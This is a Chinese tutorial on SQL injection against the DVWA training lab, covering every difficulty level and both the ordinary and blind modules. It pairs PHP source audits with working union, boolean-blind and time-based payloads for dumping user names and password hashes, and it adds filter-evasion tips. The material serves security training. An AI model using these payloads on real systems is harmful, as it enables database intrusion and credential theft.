---
title: "SQL注入-DVWA靶场教程"
date: 2026-12-13
draft: true
tags: ["DVWA靶场SQL注入", "Web安全"]
categories: ["DVWA靶场"]
description: "DVWA靶场基础sql注入、盲注。"
---

> 以 DVWA 的 SQL Injection / SQL Injection (Blind) 两个模块为例，从源码审计到手工注入完整走一遍，覆盖 Low / Medium / High / Impossible 四个级别。
>
> 本文仅用于本地授权靶场学习，请勿对未授权目标使用。截图来自本地 phpStudy 环境。

---

## 0. 靶场准备

###  部署与初始化

1.下载DVWA源码，使用 phpStudy 本地部署，本地部署方便查看源码（本文环境 PHP 5.5.9 + MySQL 5.7.26）；
2. 把 DVWA 放到网站根目录，改 `config/config.inc.php` 里的数据库账号密码；
3. 浏览器访问 `http://localhost:8080/dvwa/setup.php`，点 **Create / Reset Database** 初始化；（注意使用localhost和127.0.0.1burpsuite可能抓不到包，使用自己当前的ip才行，ipconfig查看）
4. 用 `admin` / `password` 登录，左下角 **DVWA Security** 切换难度。

### 看源码

使用vscode等编辑器直接打开项目dvwa查看，sql注入部分在`dvwa/vulnerabilities/sqli/source`目录下

> 学注入一定要看源码。payload 是结果，源码才告诉你“为什么这样闭合”。

---

## 1. 通用注入思路

DVWA 的两个模块共用同一套流程：

```text
（1）判断有没有注入，是数字型还是字符型，闭合符是什么
（2）order by N 猜字段数
（3）union select 找显位
（4）取当前库、当前用户、版本
（5）取表名
（6）取字段名
（7）取数据
```

盲注模块把（3）之后换成“逐字符猜”，思路不变。

---

## 2. SQL Injection · Low

### 2.1 源码审计

```php
<?php
if( isset( $_REQUEST[ 'Submit' ] ) ) {
    $id = $_REQUEST[ 'id' ];
    switch ($_DVWA['SQLI_DB']) {
        case MYSQL:
            $query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
            $result = mysqli_query($GLOBALS["___mysqli_ston"], $query)
                or die( '<pre>' . mysqli_error(...) . '</pre>' );
            while( $row = mysqli_fetch_assoc( $result ) ) {
                $first = $row["first_name"];
                $last  = $row["last_name"];
                $html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
            }
```
问题：
1. `$id = $_REQUEST['id']` —— GET/POST/Cookie 都收，**没有任何过滤**；
2. `WHERE user_id = '$id'` —— 变量被单引号包裹，是**字符型**；
3. `or die(mysqli_error(...))` —— 报错会直接打印到页面，**报错注入也能打**。

### 2.2 判断注入类型

先输入 `1`，看正常回显（`?id=1` 说明走 GET）：

![图 01：id=1 的正常回显，先记住基线](images/01.png)

输入 `1'`，页面报错：

![图 02：单引号打破引号配对，说明输入直接进了 SQL](images/02.png)

继续用布尔条件确认：

```sql
1' and '1'='1     -- 正常
1' and '1'='2     -- 无回显
```

![图 03：and '1'='1 正常回显](images/03.png)

![图 04：and '1'='2 无回显，逻辑真的生效了](images/04.png)

结论：**字符型注入，单引号闭合**。注释用 `#`（URL 里写 `%23`）或 `--+`。

### 2.3 猜字段数

```sql
1' order by 1#
1' order by 2#
1' order by 3#    -- 报错
```

![图 05：order by 1 正常](images/05.png)

![图 06：order by 3 报 Unknown column，说明只有 2 列](images/06.png)

报错前一个数字就是列数：**2 列**。

### 2.4 联合查询找显位

```sql
1' union select 1,2#
```

![图 07：两个位置都回显，1 和 2 都能用](images/07.png)

因为原查询本身有结果，页面会同时显示原记录和 union 那条。想看纯注入结果，把前半句改成 `-1'`。

### 2.5 取库名、用户、版本

```sql
1' union select database(),user()#
```

![图 08：库名 dvwa，执行用户 root@localhost](images/08.png)

```sql
1' union select version(),@@version_compile_os#
```

![图 09：MySQL 5.7.26，系统 Win64](images/09.png)

### 2.6 取表名

```sql
1' union select 1,group_concat(table_name)
  from information_schema.tables where table_schema=database()#
```

![图 10：一次带出所有表名](images/10.png)

> **坑点：collation 报错**
> 有时页面会报 `Illegal mix of collations for operation 'UNION'`，原因是 union 上下两段查询的字符集排序规则不一致，`information_schema` 里的表和业务表不同。
> 两种解决办法：
> 1. payload 里强制转换：`group_concat(table_name) collate utf8_unicode_ci`；
> 2. phpMyAdmin 里把 `dvwa` 库所有字段的排序规则改成 `utf8_general_ci`，重启 MySQL 再刷新。
> 3. 详细的解决方法CSDN上有，也可以直接问ai

![图 11：collation 不一致导致的 UNION 报错](images/11.png)

### 2.7 取字段名

```sql
1' union select 1,group_concat(column_name)
  from information_schema.columns where table_name='users'#
```

![图 12：users 表的全部字段名](images/12.png)

### 2.8 取数据

```sql
1' union select user,password from users#
```

![图 13：5 个用户和对应的密码 hash](images/13.png)

拖出来的是 32 位十六进制，说明是 MD5。可以直接去在线平台或本地字典跑：

```text
admin    5f4dcc3b5aa765d61d8327deb882cf99  → password
gordonb  e99a18c428cb38d5f260853678922e03  → abc123
```

> MD5 的特征：**固定 32 位、只含 0-9a-f**。看到这串先怀疑 MD5，再拿去查表。

### 2.9 Low 小结

```sql
1' and '1'='1                      -- 判类型
1' order by 2#                     -- 列数
1' union select 1,2#               -- 显位
1' union select database(),user()# -- 库/用户
1' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()#
1' union select 1,group_concat(column_name) from information_schema.columns where table_name='users'#
1' union select user,password from users#
```

---

## 3. SQL Injection · Medium

### 3.1 源码审计

```php
$id = $_POST[ 'id' ];
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

两处关键变化：

1. **从 GET 换成 POST**：参数不在 URL 里，得用 HackBar 或 Burp 改包；
2. **加了 `mysqli_real_escape_string`**：把 `'`、`"`、`\` 等转义。

但漏洞还在，因为：

```php
WHERE user_id = $id;    // $id 没有引号包裹！
```

`mysqli_real_escape_string` 只对**被引号包裹的字符型**有效。这里 `$id` 是裸的数字位置，转义了引号也没用——**这是数字型注入**。

### 3.2 复现

页面上只能从下拉框选 1～5，没法直接输入，所以用 HackBar 发 POST：

```text
URL:  http://靶场/dvwa/vulnerabilities/sqli/
POST: id=1&Submit=Submit
Cookie: security=medium; PHPSESSID=...
```

判断类型：

```sql
id=1 and 1=2#     -- 无回显，逻辑生效
id=1'             -- 报错（引号被转义成 \'）
```

第一条证明注入存在，第二条提示是数字型（不需要闭合引号）。

猜列数和显位：

```sql
id=1 order by 3#            -- 报错 → 2 列
id=1 union select 1,2#
id=1 union select database(),user()#
id=1 union select version(),@@version_compile_os#
```

取表名、字段名：

```sql
id=1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()#
```

取字段名时，`table_name='users'` 里的引号会被转义，用十六进制代替：

```sql
id=1 union select 1,group_concat(column_name)
  from information_schema.columns where table_name=0x7573657273#
```

`0x7573657273` 就是 `users` 的十六进制。

取数据：

```sql
id=1 union select user,password from users#
```

> **Medium 的教学意义**：做了转义 ≠ 安全。只要 SQL 结构里还有“不用引号包裹的拼接位”，转义就形同虚设。

---

## 4. SQL Injection · High

### 4.1 源码审计

```php
if( isset( $_SESSION[ 'id' ] ) ) {
    $id = $_SESSION[ 'id' ];
    $query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query)
        or die( '<pre>Something went wrong.</pre>' );
```

两个变化：

1. **输入先存 session**：在新页面输入 ID，服务器存进 `$_SESSION['id']`，再跳转到结果页查询——页面直接提交 payload 不再生效，自动化工具也不好扫；
2. **加了 `LIMIT 1`**：只返回第一条结果。

但 `$id` 仍然直接拼进 SQL，还是**字符型注入**。

### 4.2 复现

先点进输入页，填入 payload 提交，页面跳转后看结果：

```sql
1' and 1=2#      -- 无回显，逻辑生效 → 字符型
1' order by 3#   -- 报错 → 2 列
```

![图 14：High 级别的结果页，输入通过 session 带入](images/14.png)

![图 15：order by 3 报错，同样只有 2 列](images/15.png)

其余步骤和 Low 完全一样，只是**如果 payload 要放 URL 里，`#` 必须编码成 `%23`**，因为浏览器会把 `#` 当锚点，不发给服务器。

> `LIMIT 1` 只是限制返回条数，不影响 union 注入：union 的结果本身只有一行。

---

## 5. SQL Injection · Impossible

Impossible 级别是标准答案，源码：

```php
checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

$id = $_GET[ 'id' ];
if( is_numeric( $id ) ) {
    $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
    $data->bindParam( ':id', $id, PDO::PARAM_INT );
    $data->execute();
    ...
}
```

三层防护：
1. **Anti-CSRF token**：请求必须带一次性 token；
2. **`is_numeric()` 白名单式校验**：不是数字直接拒；
3. **PDO 预处理 + `PDO::PARAM_INT` 绑定**：SQL 结构和数据彻底分离。
---

## 6. SQL Injection (Blind) · Low

### 6.1 源码审计

```php
$id = $_GET[ 'id' ];
$getid = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $getid);  // 去掉了 or die
$num = @mysqli_num_rows( $result );                          // @ 抑制报错
if( $num > 0 ) {
    echo '<pre>User ID exists in the database.</pre>';
} else {
    header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );
    echo '<pre>User ID is MISSING from the database.</pre>';
}
```

和 Low 的区别：

- 去掉了 `or die(mysqli_error())`，**不显示数据库错误**；
- 用 `@mysqli_num_rows()` 抑制报错；
- 页面只有两种结果：`exists` 或 `MISSING`。

这就是典型的盲注场景：**不回显数据，也不回显错误**。

### 6.2 判断注入类型

```sql
1' and 1=1#    -- exists
1' and 1=2#    -- MISSING
```

![图 16：1' and 1=1 返回 exists](images/16.png)

![图 17：1' and 1=2 返回 MISSING](images/17.png)

页面出现真假两种结果，说明是**布尔盲注**，且单引号能闭合 → 字符型。

再用数字型对照一次：

```sql
1 and 1=1#     -- exists
1 and 1=2#     -- 正常应返回 MISSING
```

如果 `1 and 1=2` 也返回 `exists`，说明这组对照没有生效，不能据此判定类型；**类型判断以单引号能否闭合、布尔条件是否产生差异为准。**

### 6.3 布尔盲注：猜库名

先猜长度：

```sql
1' and length(database())>10#    -- MISSING
1' and length(database())>5#     -- MISSING
1' and length(database())=4#     -- exists
```

再逐字符猜。`substr(字符串, 起始位置, 长度)` 的起始位置从 1 开始：

```sql
1' and ascii(substr(database(),1,1))>50#    -- exists
1' and ascii(substr(database(),1,1))=100#   -- exists → 第 1 位是 'd'
1' and ascii(substr(database(),2,1))=118#   -- 'v'
1' and ascii(substr(database(),3,1))=119#   -- 'w'
1' and ascii(substr(database(),4,1))=97#    -- 'a'
```

得到库名 `dvwa`。

### 6.4 猜表

先猜表数量：

```sql
1' and (select count(table_name) from information_schema.tables where table_schema=database())>5#  -- MISSING
1' and (select count(table_name) from information_schema.tables where table_schema=database())=1#  -- exists
```

再猜表名长度（`limit 0,1` 取第一张表）：

```sql
1' and length(substr((select table_name from information_schema.tables
  where table_schema=database() limit 0,1),1))=5#   -- exists
```

最后逐字符猜表名：

```sql
1' and ascii(substr((select table_name from information_schema.tables
  where table_schema=database() limit 0,1),1,1))=117#   -- 'u'
```

拼出 `users`。

> 不同 DVWA 版本库里可能有 `users`、`guestbook` 两张表，数量以实际回显为准，思路不变。

### 6.5 猜字段

```sql
-- 字段数量
1' and (select count(column_name) from information_schema.columns
  where table_schema=database() and table_name='users')=8#

-- 第一个字段长度
1' and length(substr((select column_name from information_schema.columns
  where table_name='users' limit 0,1),1))=7#

-- 逐字符
1' and ascii(substr((select column_name from information_schema.columns
  where table_name='users' limit 0,1),1,1))=117#
```

还可以用“全名碰撞”直接验证字段是否存在：

```sql
1' and (select count(*) from information_schema.columns
  where table_schema=database() and table_name='users' and column_name='password')=1#
```

### 6.6 取数据

先猜长度：

```sql
1' and length((select user from users limit 0,1))=5#       -- admin
1' and length((select password from users limit 0,1))=32#  -- MD5
```

再逐字符，或者直接用已知值碰撞：

```sql
1' and (select count(*) from users
  where user='admin' and password='5f4dcc3b5aa765d61d8327deb882cf99')=1#
```

`exists` 说明账号密码就是 `admin` / `password`（MD5 反查所得）。

> 手工猜完一个 32 位 MD5 要几百次请求，**盲注的现实是交给脚本或 sqlmap**。但原理必须手工跑通一遍，否则工具报错你也不知道错在哪。

---

## 7. 时间盲注

页面连真假差异都没有时，用 `sleep()` 制造延迟：

```sql
1' and sleep(5)#                  -- 明显延迟，确认注入
1' and if(1=1,sleep(5),0)#        -- 真：延迟
1' and if(1=2,sleep(5),0)#        -- 假：立刻返回
```

![图 18：sleep(5) 的请求，页面要等 5 秒才返回](images/18.png)

`if(条件, 成立执行, 不成立执行)`。把布尔盲注的条件原样塞进 `if` 的第一个参数：

```sql
1' and if(length(database())=4,sleep(5),0)#
```

![图 19：库名长度为 4 时延迟，说明 dvwa](images/19.png)

```sql
1' and if(ascii(substr(database(),1,1))=100,sleep(5),0)#
```

![图 20：第 1 个字符 ASCII 为 100，即 'd'](images/20.png)

猜表、猜字段同理：

```sql
1' and if((select count(table_name) from information_schema.tables
  where table_schema=database())=1,sleep(5),0)#

1' and if(ascii(substr((select table_name from information_schema.tables
  where table_schema=database() limit 0,1),1,1))=117,sleep(5),0)#
```

> 为什么页面有时显示 `MISSING`？因为 `sleep()` 的返回值是 0，整个条件变成假，页面自然按“不存在”渲染；**判断依据是响应时间，不是页面文字**。

实战注意：

- 先测正常请求的基线耗时，阈值取 3～5 倍；
- `sleep(0.5)` 比 `sleep(5)` 更隐蔽也更快；
- `sleep` 被过滤时换 `benchmark(10000000,md5(1))`；
- 网络抖动会骗人，关键字符多测一次。

---

## 8. 四个级别对照

| 级别 | 输入方式 | 防护 | 注入类型 | 绕过关键 |
| --- | --- | --- | --- | --- |
| Low | GET `?id=` | 无 | 字符型 | `'` 闭合 + union |
| Medium | POST `id=` | `mysqli_real_escape_string`，但无引号包裹 | 数字型 | 不需要引号；引号被过滤时用 `0x...` |
| High | 输入页 → `$_SESSION` | session + `LIMIT 1` | 字符型 | 分两步提交；`#` 编码成 `%23` |
| Impossible | GET | token + `is_numeric` + PDO 预处理 | 无 | 打不进去 |

盲注模块同理：Low 无防护；Medium/High 的盲注关卡也做了类似处理，可以自己按上面的方法推一遍。

---

## 9. 常见坑

1. **`#` 在 URL 里不生效**：浏览器当锚点，必须写 `%23`；POST body 里可以正常用。
2. **`order by` 的 N 是列序号**：报错只能说明“没有第 N 列”，不能反推具体列名。
3. **union 列数不一致**：报 `different number of columns`，回去重新 `order by`。
4. **忘了让原查询为空**：`-1'` 不加，页面显示的是原数据。
5. **引号被转义**：用 `0x...` 十六进制或 `char()` 代替字符串。
6. **collation 报错**：`collate utf8_unicode_ci` 或统一表排序规则。
7. **`group_concat` 截断**：默认 1024 字节，长数据分段。
8. **把 hash 当明文**：32 位十六进制先怀疑 MD5，别直接拿去登录。
9. **盲注手工猜太久**：写脚本或 sqlmap，别硬猜 32 位。
10. **切换难度后 session 残留**：重新登录或刷新，避免用旧 session 复现。

---

## 10. 从 DVWA 到真实场景

DVWA 的 payload 之所以“这么顺”，是因为它把错误、数据、状态都直接摆给你看。真实目标通常：

- 有 WAF，关键字要变形；
- 有统一错误页，报错注入失效；
- 参数在 JSON、Header、加密串里；
- 有权限隔离，拖不到别的库。

所以练完 DVWA 后，建议接着做 sqli-labs 补闭合和 Header 注入，再用 sqlmap 练“验证 + 自动化”，最后回到代码层学预编译和白名单——**会打是为了会修**。

---
